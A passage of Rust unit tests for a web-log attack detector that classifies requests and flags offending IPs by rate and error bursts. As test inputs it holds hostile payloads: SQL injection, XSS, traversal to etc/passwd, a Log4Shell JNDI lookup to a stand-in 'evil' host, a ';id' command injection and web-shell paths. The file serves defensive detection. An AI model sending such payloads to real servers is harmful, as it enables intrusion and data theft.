            .contains(&super::Kind::Ssrf)
        );
        assert!(!super::classify(&req("/search?q=rust"), &rules).contains(&super::Kind::Ssrf));
    }

    use super::*;

    fn line(ip: &str, req: &str, status: u16, ua: &str) -> String {
        format!("{ip} - - [08/Dec/2026:01:00:00 +0000] \"{req}\" {status} 512 \"-\" \"{ua}\"")
    }

    fn rules() -> Rules {
        Rules::new(vec![], vec![])
    }

    const T: Thresholds = Thresholds::DEFAULT;

    fn kinds(req: &str, status: u16, ua: &str) -> Vec<Kind> {
        let l = line("203.0.113.9", req, status, ua);
        classify(&parse_line(&l).unwrap(), &rules())
    }

    #[test]
    fn parses_ast_log_and_catches_cmd_injection_and_sh_shell() {
        let line = r#"2026-12-09T11:33:14.307043105+00:00 - GET /api/ping?host=127.0.0.1;id ua="ARTEX/1.0" body="" flags=[]"#;
        let req = parse_line(line).expect("ast line should parse");
        assert_eq!(req.ip, "127.0.0.1".parse::<IpAddr>().unwrap());
        assert_eq!(req.ua, "ARTEX/1.0");
        let rules = Rules::with_deception(vec![], vec![], vec![], true);
        let kinds = classify(&req, &rules);
        assert!(kinds.contains(&Kind::Injection));
        assert!(kinds.contains(&Kind::Scanner));

        let sh_req = Req {
            ip: "127.0.0.1".parse().unwrap(),
            method: "GET".into(),
            target: "/uploads/shell.sh".into(),
            status: 200,
            ua: "ARTEX/1.0".into(),
            ts: None,
        };
        assert!(classify(&sh_req, &rules).contains(&Kind::Webshell));
    }

    #[test]
    fn parses_combined_and_common() {
        let r = parse_line(&line(
            "2001:db8::1",
            "GET /a?b=\\\"c HTTP/1.1",
            200,
            "Mozilla/5.0",
        ))
        .unwrap();
        assert_eq!(r.ip, "2001:db8::1".parse::<IpAddr>().unwrap());
        assert_eq!(r.method, "GET");
        assert_eq!(r.target, "/a?b=\\\"c");
        assert_eq!(r.status, 200);
        assert_eq!(r.ua, "Mozilla/5.0");
        let common = "198.51.100.4 - - [08/Dec/2026:01:00:00 +0000] \"GET / HTTP/1.0\" 404 0";
        let r = parse_line(common).unwrap();
        assert_eq!((r.status, r.ua.as_str()), (404, ""));
        assert!(parse_line("not a log line").is_none());
        assert!(
            parse_line("1.2.3.4 - - [x] \"\\x16\\x03\\x01\" 400 0 \"-\" \"-\"").is_some(),
            "binary junk still counted"
        );
    }

    #[test]
    fn detects_attacks() {
        assert_eq!(
            kinds(
                "GET /item?id=1%27%20UNION%20SELECT%20pass HTTP/1.1",
                200,
                "x"
            ),
            vec![Kind::Sqli]
        );
        assert_eq!(
            kinds("GET /q?id=1%2527/**/or/**/1=1-- HTTP/1.1", 200, "x"),
            vec![Kind::Sqli],
            "double-encoded, comment-split"
        );
        assert_eq!(
            kinds(
                "GET /s?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1",
                200,
                "x"
            ),
            vec![Kind::Xss]
        );
        assert_eq!(
            kinds("GET /dl?f=..%2F..%2Fetc%2Fpasswd HTTP/1.1", 200, "x"),
            vec![Kind::Traversal]
        );
        assert_eq!(
            kinds("GET / HTTP/1.1", 200, "${jndi:ldap://evil/a}"),
            vec![Kind::Injection],
            "Log4Shell in the user agent"
        );
        assert_eq!(
            kinds("GET /.env HTTP/1.1", 404, "x"),
            vec![Kind::Probe, Kind::Error]
        );
        assert_eq!(
            kinds("GET /app/.git/config HTTP/1.1", 403, "x"),
            vec![Kind::Probe, Kind::AuthError]
        );
        assert_eq!(
            kinds("GET / HTTP/1.1", 200, "sqlmap/1.8"),
            vec![Kind::Scanner]
        );
        assert_eq!(
            kinds("POST /wp-login.php HTTP/1.1", 200, "x"),
            vec![Kind::Login]
        );
        assert_eq!(
            kinds("GET /login HTTP/1.1", 200, "x"),
            vec![],
            "GET is not an attempt"
        );
    }

    #[test]
    fn ignores_normal_traffic() {
        for req in [
            "GET / HTTP/1.1",
            "GET /blog/2026/12/union-station-review HTTP/1.1",
            "GET /search?q=select+a+union+rep HTTP/1.1",
            "GET /static/app.js?v=3 HTTP/1.1",
            "POST /api/orders HTTP/1.1",
            "GET /env/settings HTTP/1.1",
        ] {
            assert_eq!(kinds(req, 200, "Mozilla/5.0"), vec![], "{req}");
        }
    }

    #[test]
    fn masks_secrets_in_samples() {
        assert_eq!(
            sample("/cb?api_key=sk_live_abcdef&q=1' or 1=1"),
            "/cb?api_key=***&q=1' or 1=1"
        );
        assert!(sample(&"/a".repeat(200)).chars().count() <= 120);
        // Encoded keys, `=` and `&` don't hide a secret.
        for t in [
            "/r?t%6Fken=s3cr3tvalue&x=../",
            "/r?t%25256Fken=s3cr3tvalue",
            "/r?token%3Ds3cr3tvalue",
            "/r?a=1%26password%3Ds3cr3tvalue",
        ] {
            assert!(!sample(t).contains("s3cr3t"), "{t} -> {}", sample(t));
        }
        assert_eq!(sample("/r?q=1&page=2"), "/r?q=1&page=2");
    }

    #[test]
    fn thresholds_per_bucket() {
        let mut log = String::new();
        for _ in 0..3 {
            log += &line(
                "203.0.113.9",
                "GET /?id=1%27%20or%201=1-- HTTP/1.1",
                200,
                "x",
            );
            log += "\n";
        }
        for _ in 0..12 {
            log += &line("198.51.100.4", "POST /login HTTP/1.1", 401, "x");
            log += "\n";
        }
        for i in 0..5 {
            log += &line("192.0.2.7", &format!("GET /p{i} HTTP/1.1"), 404, "x");
            log += "\n";
        }
        log += &line("192.0.2.8", "GET / HTTP/1.1", 200, "Mozilla");
        let o = offenders(&log, T, &rules());
        let ips: Vec<&str> = o.iter().map(|o| o.ip.as_str()).collect();
        assert_eq!(ips, vec!["203.0.113.9", "198.51.100.4"]);
        assert_eq!(o[0].kinds["sqli"], 3);
        assert_eq!(o[1].login, 12);
        let t = Thresholds { error: 5, ..T };
        assert_eq!(offenders(&log, t, &rules()).len(), 3);
    }

    #[test]
    fn timestamps() {
        let l = line("192.0.2.1", "GET / HTTP/1.1", 200, "x");
        assert_eq!(parse_line(&l).unwrap().ts, Some(1_796_691_600));
        assert_eq!(
            parse_ts("[08/Dec/2026:08:00:00 +0700]"),
            Some(1_796_691_600),
            "offset applied"
        );
        assert_eq!(parse_ts("[01/Jan/1970:00:00:00 +0000]"), Some(0));
        assert_eq!(
            parse_ts("[29/Feb/2028:00:00:00 +0000]").map(|t| t % 86_400),
            Some(0)
        );
        assert_eq!(parse_ts("no time"), None);
    }

    #[test]
    fn web_shells() {
        assert_eq!(
            kinds("POST /wp-content/uploads/2026/12/x.php HTTP/1.1", 200, "x"),
            vec![Kind::Webshell],
            "live shell"
        );
        assert_eq!(
            kinds("GET /uploads/avatar.jpg.php?cmd=id HTTP/1.1", 200, "x"),
            vec![Kind::Webshell],
            "double extension"
        );
        assert_eq!(
            kinds("GET /uploads/a.php/x HTTP/1.1", 200, "x"),
            vec![Kind::Webshell],
            "PATH_INFO"
        );
        assert_eq!(
            kinds("GET /old/c99.php HTTP/1.1", 200, "x"),
            vec![Kind::Webshell],
            "known name anywhere"
        );
        assert_eq!(
            kinds("GET /uploads/shell.php HTTP/1.1", 404, "x"),
            vec![Kind::Probe, Kind::Error],
            "not there: a probe"
        );
        for ok in [
            "GET /wp-content/uploads/2026/12/photo.jpg HTTP/1.1",
            "GET /wp-content/plugins/x/assets/ajax.php HTTP/1.1",
            "GET /upload.php HTTP/1.1",
            "GET /index.php?page=uploads/x HTTP/1.1",
        ] {
            assert_eq!(kinds(ok, 200, "Mozilla"), vec![], "{ok}");
        }
        let custom = Rules::new(vec![], vec!["media".into()]);
        let l = line("192.0.2.1", "GET /media/x.php HTTP/1.1", 200, "x");
        assert_eq!(
            classify(&parse_line(&l).unwrap(), &custom),
            vec![Kind::Webshell]
        );
    }

    #[test]
    fn webshell_bans_on_first_request() {
        let log = line("203.0.113.5", "POST /uploads/x.php HTTP/1.1", 200, "x");
        let o = offenders(&log, T, &rules());
        assert_eq!(o.len(), 1);
        assert_eq!(o[0].webshell, 1);
        assert_eq!(o[0].shells, vec!["/uploads/x.php"]);
    }

    #[test]
    fn bursts_by_log_time_ignoring_assets() {
        let at = |sec: u32, path: &str| {
            format!(
                "198.51.100.9 - - [08/Dec/2026:01:00:{sec:02} +0000] \"GET {path} HTTP/1.1\" 200 1 \"-\" \"Mozilla/5.0\"\n"
            )
        };
        let mut log = String::new();
        // 60 page requests within 5 seconds: machine speed.
        for i in 0..60 {
            log += &at(i / 12, &format!("/p/{i}"));
        }
        // A browser: 1 page and 80 assets in 2 seconds, then a page every 10 s.
        let human = |sec: u32, path: &str| at(sec, path).replace("198.51.100.9", "192.0.2.20");
        log += &human(0, "/");
        for i in 0..80 {
            log += &human(i / 40, &format!("/static/{i}.js"));
        }
        for i in 1..6 {
            log += &human(i * 10, &format!("/page{i}"));
        }
        let o = offenders(&log, T, &rules());
        assert_eq!(o.len(), 1, "{o:?}");
        assert_eq!(o[0].ip, "198.51.100.9");
        assert_eq!(o[0].burst, 60);
        assert!(o[0].reason(T).contains("burst 60/10s"));
    }

    #[test]
    fn parses_rfc3339_timestamps() {
        assert_eq!(parse_rfc3339("1970-01-01T00:00:00Z"), Some(0));
        assert_eq!(parse_rfc3339("2026-12-08T01:00:00Z"), Some(1_796_691_600));
        assert_eq!(
            parse_rfc3339("2026-12-08T01:00:00.123456+00:00"),
            Some(1_796_691_600)
        );
        assert_eq!(
            parse_rfc3339("2026-12-08T08:00:00+07:00"),
            Some(1_796_691_600)
        );
        assert_eq!(
            parse_rfc3339("2026-12-07T20:00:00-05:00"),
            Some(1_796_691_600)
        );
        assert_eq!(
            parse_rfc3339("2028-02-29T00:00:00Z").map(|t| t % 86_400),
            Some(0)
        );
        assert_eq!(parse_rfc3339("2026-02-29T00:00:00Z"), None);
        assert_eq!(parse_rfc3339("2026-12-08T01:00:00"), None);
        assert_eq!(parse_rfc3339("not-a-timestamp"), None);
    }

    #[test]
    fn ast_log_extracts_status_ts_and_fires_auth_error_and_rate_bursts() {
        let l = r#"2026-12-12T15:00:05.123456+00:00 198.51.100.25 GET /api/secret status=403 ua="APEX/1.0" body="status=500" flags=[]"#;
        let req = parse_line(l).expect("AST line should parse");
        assert_eq!(req.ip, "198.51.100.25".parse::<IpAddr>().unwrap());
        assert_eq!(req.method, "GET");
        assert_eq!(req.target, "/api/secret");
        assert_eq!(req.status, 403);
        assert_eq!(req.ua, "APEX/1.0");
        assert_eq!(req.ts, parse_rfc3339("2026-12-12T15:00:05Z"));
        let k = classify(&req, &rules());
        assert!(k.contains(&Kind::AuthError));
        assert!(k.contains(&Kind::Scanner));

        // Omitted status falls back to 200 while still parsing RFC3339 ts.
        let legacy = r#"2026-12-12T15:00:05Z - GET /health ua="curl/8.0" body="" flags=[]"#;
        let legacy_req = parse_line(legacy).unwrap();
        assert_eq!(legacy_req.status, 200);
        assert_eq!(legacy_req.ip, "127.0.0.1".parse::<IpAddr>().unwrap());
        assert_eq!(legacy_req.ts, parse_rfc3339("2026-12-12T15:00:05Z"));

        // Build AST logs triggering 401/403 auth bursts, 400/404 error bursts,
        // and 10s rate bursts (with STRICT_AI: auth=10, error=15, burst=20).
        let mut log = String::new();
        for i in 0..12 {
            let st = if i % 2 == 0 { 401 } else { 403 };
            log.push_str(&format!(
                "2026-12-12T15:00:{i:02}.100000+00:00 198.51.100.31 GET /api/users/{i} status={st} ua=\"Mozilla/5.0\" body=\"\" flags=[]\n"
            ));
        }
        for i in 0..16 {
            let st = if i % 2 == 0 { 400 } else { 404 };
            log.push_str(&format!(
                "2026-12-12T15:01:{i:02}.200000+00:00 198.51.100.32 GET /missing/{i} status={st} ua=\"Mozilla/5.0\" body=\"\" flags=[]\n"
            ));
        }
        for i in 0..25 {
            let sec = i % 5;
            log.push_str(&format!(
                "2026-12-12T15:02:{sec:02}.300000Z 198.51.100.33 GET /items/{i} status=200 ua=\"Mozilla/5.0\" body=\"\" flags=[]\n"
            ));
        }
        // Legitimate slow user must not be flagged.
        for i in 0..4 {
            log.push_str(&format!(
                "2026-12-12T15:03:{:02}Z 203.0.113.99 GET /page/{i} status=200 ua=\"Mozilla/5.0\" body=\"\" flags=[]\n",
                i * 15
            ));
        }

        let found = offenders(&log, Thresholds::STRICT_AI, &rules());
        let auth = found
            .iter()
            .find(|o| o.ip == "198.51.100.31")
            .expect("auth burst offender");
        assert_eq!(auth.auth, 12);

        let err = found
            .iter()
            .find(|o| o.ip == "198.51.100.32")
            .expect("error burst offender");
        assert_eq!(err.error, 16);

        let burst = found
            .iter()
            .find(|o| o.ip == "198.51.100.33")
            .expect("rate burst offender");
        assert_eq!(burst.burst, 25);

        assert!(found.iter().all(|o| o.ip != "203.0.113.99"));
    }
}
